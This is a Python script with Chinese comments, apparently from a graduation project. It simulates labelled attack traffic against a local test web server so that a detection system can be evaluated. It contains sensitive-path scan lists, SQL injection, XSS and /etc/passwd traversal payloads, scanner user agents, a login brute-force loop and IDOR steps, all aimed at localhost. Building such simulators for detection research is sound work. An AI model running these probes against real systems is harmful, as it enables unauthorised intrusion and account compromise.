#!/usr/bin/env python3
# 运行位置：宿主机（靶机即宿主机；攻击源）
"""
受控攻击模拟器（生成带真值的攻击流量）

设计原则
--------
1. 纯标准库，零依赖 —— 在 python:3.11-slim 容器、WSL、宿主机都能直接跑。
2. 支持 --src-ip 绑定源地址。Linux 环回 127.0.0.0/8 全部可用，
   因此可以在一台机器上造出"多个攻击源 IP"，这是按源 IP 聚合告警的前提。
   Windows 原生只支持 127.0.0.1，故推荐在 WSL 或容器内运行。
3. 每个动作同时写一条真值（ground truth）到 JSONL，供第五章算链级指标。

典型用法
--------
  # 四个攻击源并行（WSL 内，nginx 在 8080）
  python sim_attacks.py --target http://127.0.0.1:8080 --src-ip 127.0.0.2 --scenario scan
  python sim_attacks.py --target http://127.0.0.1:8080 --src-ip 127.0.0.3 --scenario brute
  python sim_attacks.py --target http://127.0.0.1:8080 --src-ip 127.0.0.4 --scenario unauth
  python sim_attacks.py --target http://127.0.0.1:8080 --src-ip 127.0.0.5 --scenario sqli

  # 背景正常流量
  python sim_attacks.py --target http://127.0.0.1:8080 --src-ip 127.0.0.1 --scenario normal --duration 300
"""

import argparse
import http.client
import json
import os
import random
import socket
import string
import sys
import time
from datetime import datetime, timedelta, timezone
from urllib.parse import urlsplit, urlencode

TZ = timezone(timedelta(hours=8))
UA_SCAN = "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"
UA_DIRSEARCH = "dirsearch/0.4.3 (python 3.11)"
UA_HYDRA = "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)"
UA_SQLMAP = "sqlmap/1.7.2#stable (https://sqlmap.org)"

SCAN_PATHS = [
    "/.git/config", "/.svn/entries", "/.env", "/.aws/credentials",
    "/wp-admin/", "/wp-login.php", "/wp-content/", "/xmlrpc.php",
    "/phpmyadmin/", "/pma/", "/adminer.php", "/db.php",
    "/backup.zip", "/backup.tar.gz", "/www.zip", "/site.sql",
    "/config.php", "/config.php.bak", "/web.config", "/server-status",
    "/actuator/env", "/actuator/health", "/swagger-ui.html", "/v2/api-docs",
    "/console", "/jmx-console", "/manager/html", "/solr/admin",
    "/api/v1/users", "/admin/users", "/admin/login", "/robots.txt",
    "/sitemap.xml", "/crossdomain.xml", "/README.md", "/CHANGELOG.md",
]

SQLI_PAYLOADS = [
    "' OR 1=1--",
    "' UNION SELECT NULL,NULL,NULL--",
    "1' AND SLEEP(5)--",
    "' OR '1'='1",
    "admin'--",
    "%27%20OR%201%3D1--",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "javascript:alert(document.cookie)",
]

TRAVERSAL = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "/static/../../etc/shadow",
]

NORMAL_PATHS = ["/", "/product/1", "/product/7", "/product/23", "/search?q=shoes",
                "/search?q=book", "/login", "/logout"]

NORMAL_UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/126.0.2592.87",
]


# ------------------------------------------------------------------ 基础 HTTP
class Client:
    def __init__(self, target, src_ip=None, timeout=5.0, xff=None):
        u = urlsplit(target)
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == "https" else 80)
        self.scheme = u.scheme
        self.src_ip = src_ip
        self.xff = xff
        self.timeout = timeout

    def request(self, method, path, headers=None, body=None, cookie=None):
        h = {"User-Agent": random.choice(NORMAL_UA), "Host": self.host, "Connection": "close"}
        if headers:
            h.update(headers)
        if self.xff:
            h["X-Forwarded-For"] = self.xff
        if cookie:
            h["Cookie"] = cookie
        src = (self.src_ip, 0) if self.src_ip else None
        conn = http.client.HTTPConnection(self.host, self.port, timeout=self.timeout,
                                          source_address=src)
        try:
            conn.request(method, path, body=body, headers=h)
            resp = conn.getresponse()
            resp.read()
            return resp.status, dict(resp.getheaders())
        except (socket.error, OSError) as e:
            print(f"  [warn] {method} {path} -> {e}", file=sys.stderr)
            return 0, {}
        finally:
            try:
                conn.close()
            except Exception:
                pass

    def login(self, user, pw):
        body = urlencode({"username": user, "password": pw})
        status, hdrs = self.request(
            "POST", "/login", body=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
        sid = None
        sc = hdrs.get("Set-Cookie", "")
        if "sid=" in sc:
            sid = sc.split("sid=")[1].split(";")[0]
        return status, sid


# ------------------------------------------------------------------ 真值输出
class Truth:
    def __init__(self, path, src_ip):
        self.path = path
        self.src_ip = src_ip
        os.makedirs(os.path.dirname(os.path.abspath(path)) or ".", exist_ok=True)

    def emit(self, stage, category, target, extra=None):
        rec = {
            "ts": datetime.now(TZ).isoformat(timespec="milliseconds"),
            "ts_epoch": round(time.time(), 3),
            "src_ip": self.src_ip,
            "stage": stage,
            "category": category,
            "target": target,
            "source": "self",
        }
        if extra:
            rec.update(extra)
        with open(self.path, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        return rec


# ------------------------------------------------------------------ 场景
def scenario_scan(c, truth, count, jitter):
    """目录/端口扫描：多路径 404，短间隔，特征是高路由熵 + 高 404 比例。"""
    ua = random.choice([UA_SCAN, UA_DIRSEARCH])
    for i in range(count):
        p = SCAN_PATHS[i % len(SCAN_PATHS)]
        st, _ = c.request("GET", p, headers={"User-Agent": ua})
        truth.emit("RECON", "scan", p, {"status": st})
        time.sleep(random.uniform(*jitter))
    print(f"[scan] {count} 请求完成，UA={ua[:30]}...")


def scenario_brute(c, truth, attempts, jitter, user="admin", success=True):
    """登录爆破：对 /login 连续失败；success=False 时只留失败，不做成功登录。"""
    ua = UA_HYDRA
    for i in range(attempts):
        pw = "".join(random.choice(string.ascii_lowercase) for _ in range(8))
        st, _ = c.login(user, pw)
        truth.emit("BRUTE", "brute", "/login", {"status": st, "attempt": i + 1, "user": user})
        time.sleep(random.uniform(*jitter))

    if not success:
        print(f"[brute] {attempts} 次失败后未尝试成功登录（--no-success）")
        return None
    st, sid = c.login(user, {"admin": "admin123", "alice": "alice123", "bob": "bob123"}.get(user, "x"))
    truth.emit("AUTH", "brute_success", "/login", {"status": st, "user": user})
    print(f"[brute] {attempts} 次失败后登录结果 status={st}, sid={'ok' if sid else 'none'}")
    return sid


def scenario_unauth(c, truth, jitter, user="alice"):
    """越权：普通用户直接访问他人资源与后台接口。"""
    st, sid = c.login(user, "alice123")
    truth.emit("AUTH", "login", "/login", {"status": st, "user": user})
    if not sid:
        print("[unauth] 登录失败，检查站点口令", file=sys.stderr)
        return
    cookie = f"sid={sid}"

    steps = [
        ("GET", f"/api/user/{3}", "unauth_idor"),
        ("GET", f"/api/user/{1}", "unauth_idor"),
        ("GET", "/admin", "unauth_admin"),
        ("GET", "/admin/users", "unauth_admin"),
    ]
    for method, path, cat in steps:
        st, _ = c.request(method, path, headers={"User-Agent": random.choice(NORMAL_UA)}, cookie=cookie)
        truth.emit("EXPLOIT", "unauth", path, {"status": st, "user": user})
        print(f"[unauth] {method} {path} -> {st}")
        time.sleep(random.uniform(*jitter))


def scenario_sqli(c, truth, jitter):
    """注入探测：参数携带 SQLi/XSS/穿越载荷，返回 200 但 URL 特征明显。"""
    ua = UA_SQLMAP
    for p in SQLI_PAYLOADS + XSS_PAYLOADS + TRAVERSAL:
        # 穿越载荷也放进 q 查询参数：直接写 .. 开头的请求行会被 nginx 400 拒绝且不应用
        # realip（access.log 变成 127.0.0.1）；放进 query 仍命中 INJECT 正则，同时保留 XFF 源。
        if p.startswith("..") or p.startswith("/static"):
            path = "/search?q=" + p
        else:
            path = "/search?" + urlencode({"q": p})
        st, _ = c.request("GET", path, headers={"User-Agent": ua})
        truth.emit("EXPLOIT", "inject", path, {"status": st})
        time.sleep(random.uniform(*jitter))
    print(f"[sqli] {len(SQLI_PAYLOADS + XSS_PAYLOADS + TRAVERSAL)} 次注入探测完成")


def scenario_normal(c, truth, duration_s, jitter):
    """背景流量：模拟正常用户，用于建立访问基线。"""
    end = time.time() + duration_s
    n = 0
    while time.time() < end:
        p = random.choice(NORMAL_PATHS)
        ua = random.choice(NORMAL_UA)
        st, _ = c.request("GET", p, headers={"User-Agent": ua})
        n += 1
        if random.random() < 0.05:
            st, _ = c.login("alice", "alice123")
            truth.emit("NORMAL", "login", "/login", {"status": st, "user": "alice"})
        time.sleep(random.uniform(*jitter))
    print(f"[normal] 产生 {n} 次正常请求")


# ------------------------------------------------------------------ main
def main():
    ap = argparse.ArgumentParser(description="受控攻击模拟器（毕设实验用）")
    ap.add_argument("--target", default="http://127.0.0.1:8080", help="站点入口")
    ap.add_argument("--scenario", required=True,
                    choices=["scan", "brute", "unauth", "sqli", "normal", "all"])
    ap.add_argument("--src-ip", default=None, help="绑定源 IP（127.0.0.2 等）")
    ap.add_argument("--xff", "--x-forwarded-for", dest="xff", default=None,
                    help="用 X-Forwarded-For 传演练公网源 IP（需 nginx realip；只影响日志归属，不建立外部连接）")
    ap.add_argument("--count", type=int, default=40, help="scan/brute 的次数")
    ap.add_argument("--duration", type=int, default=120, help="normal 场景持续秒数")
    ap.add_argument("--jitter", type=float, nargs=2, default=(0.05, 0.25),
                    metavar=("MIN", "MAX"), help="请求间隔随机范围（秒）")
    ap.add_argument("--user", default="admin", help="brute 目标账号")
    ap.add_argument("--no-success", action="store_true",
                    help="brute/all：N 次失败后不做成功登录，只产生 R_BRUTE，不产生 R_BRUTE_SUCCESS/AUTH")
    ap.add_argument("--truth", default="data/groundtruth/self.jsonl")
    args = ap.parse_args()

    if args.src_ip and args.src_ip != "127.0.0.1":
        # 提前探测，避免整场实验都跑在错误假设上
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.bind((args.src_ip, 0))
            s.close()
        except OSError as e:
            print(f"[fatal] 无法绑定源 IP {args.src_ip}: {e}\n"
                  f"        Windows 原生只支持 127.0.0.1；请在 WSL/Linux 下运行，"
                  f"或改用不做 IP 绑定的容器。", file=sys.stderr)
            sys.exit(2)

    c = Client(args.target, src_ip=args.src_ip, xff=args.xff)
    truth = Truth(args.truth, args.xff or args.src_ip or "127.0.0.1")
    print(f"[start] target={args.target} src={args.src_ip or 'default'} xff={args.xff or '-'} "
          f"scenario={args.scenario} truth={args.truth}")

    j = tuple(args.jitter)
    if args.scenario == "scan":
        scenario_scan(c, truth, args.count, j)
    elif args.scenario == "brute":
        scenario_brute(c, truth, args.count, j, user=args.user, success=not args.no_success)
    elif args.scenario == "unauth":
        scenario_unauth(c, truth, j)
    elif args.scenario == "sqli":
        scenario_sqli(c, truth, j)
    elif args.scenario == "normal":
        scenario_normal(c, truth, args.duration, (0.3, 1.5))
    elif args.scenario == "all":
        # 一条完整攻击链：扫描 -> 爆破 -> 登录成功（--no-success 可跳过） -> 注入
        scenario_scan(c, truth, 30, (0.05, 0.2))
        time.sleep(2)
        scenario_brute(c, truth, 15, (0.1, 0.3), success=not args.no_success)
        time.sleep(2)
        scenario_sqli(c, truth, (0.1, 0.3))

    print("[done]")


if __name__ == "__main__":
    main()
